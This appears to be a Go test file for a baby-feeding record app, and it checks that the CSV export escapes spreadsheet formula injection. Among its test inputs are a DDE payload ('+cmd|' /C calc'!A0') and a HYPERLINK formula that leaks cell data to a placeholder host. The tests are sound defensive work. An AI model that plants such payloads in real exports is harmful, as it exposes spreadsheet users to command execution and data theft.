package app

import (
	"encoding/csv"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestCellStringNeutralizesCSVFormulaPrefixes(t *testing.T) {
	tests := []struct {
		name  string
		value any
		want  string
	}{
		{name: "equals", value: "=SUM(A1:A2)", want: "'=SUM(A1:A2)"},
		{name: "plus", value: "+cmd|' /C calc'!A0", want: "'+cmd|' /C calc'!A0"},
		{name: "minus", value: "-2+3", want: "'-2+3"},
		{name: "at sign", value: "@SUM(A1:A2)", want: "'@SUM(A1:A2)"},
		{name: "leading tab", value: "\t=SUM(A1:A2)", want: "'\t=SUM(A1:A2)"},
		{name: "leading carriage return", value: "\r=SUM(A1:A2)", want: "'\r=SUM(A1:A2)"},
		{name: "leading line feed", value: "\n=SUM(A1:A2)", want: "'\n=SUM(A1:A2)"},
		{name: "leading space then formula", value: " =SUM(A1:A2)", want: "' =SUM(A1:A2)"},
		{name: "mixed whitespace then formula", value: " \t\r\n=SUM(A1:A2)", want: "' \t\r\n=SUM(A1:A2)"},
		{name: "plain text", value: "正常备注,含逗号", want: "正常备注,含逗号"},
		{name: "existing apostrophe", value: "'=SUM(A1:A2)", want: "'=SUM(A1:A2)"},
		{name: "negative float remains numeric", value: float64(-1.5), want: "-1.5"},
		{name: "negative integer remains numeric", value: int64(-2), want: "-2"},
		{name: "nil", value: nil, want: ""},
	}
	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			if got := cellString(test.value); got != test.want {
				t.Fatalf("cellString(%#v) = %q, want %q", test.value, got, test.want)
			}
		})
	}
}

func TestCSVExportNeutralizesSpreadsheetFormulas(t *testing.T) {
	application := newTestApp(t)
	cookie := loginAsAdmin(t, application)
	if _, err := application.db.ExecContext(t.Context(), `
		INSERT INTO records (baby_id, type, sub_type, amount, color, consistency, note, timestamp)
		VALUES (1, 'feed', 'formula', 60, '+color', '@stool',
		        '=HYPERLINK("https://example.invalid/?"&A1,"open")', ?)`,
		testNowTimestamp()); err != nil {
		t.Fatal(err)
	}

	response := performRequest(application,
		httptest.NewRequest(http.MethodGet, "/api/export/csv", nil), cookie)
	if response.Code != http.StatusOK {
		t.Fatalf("CSV export status = %d, body = %s", response.Code, response.Body.String())
	}
	rows, err := csv.NewReader(strings.NewReader(strings.TrimPrefix(response.Body.String(), "\ufeff"))).ReadAll()
	if err != nil {
		t.Fatalf("parse exported CSV: %v", err)
	}
	if len(rows) != 2 {
		t.Fatalf("CSV row count = %d, want 2", len(rows))
	}
	columns := make(map[string]int, len(rows[0]))
	for index, name := range rows[0] {
		columns[name] = index
	}
	wants := map[string]string{
		"颜色": "'+color",
		"性状": "'@stool",
		"备注": "'=HYPERLINK(\"https://example.invalid/?\"&A1,\"open\")",
	}
	for column, want := range wants {
		index, ok := columns[column]
		if !ok {
			t.Fatalf("exported CSV missing %q column", column)
		}
		if got := rows[1][index]; got != want {
			t.Fatalf("CSV %s = %q, want %q", column, got, want)
		}
	}
}
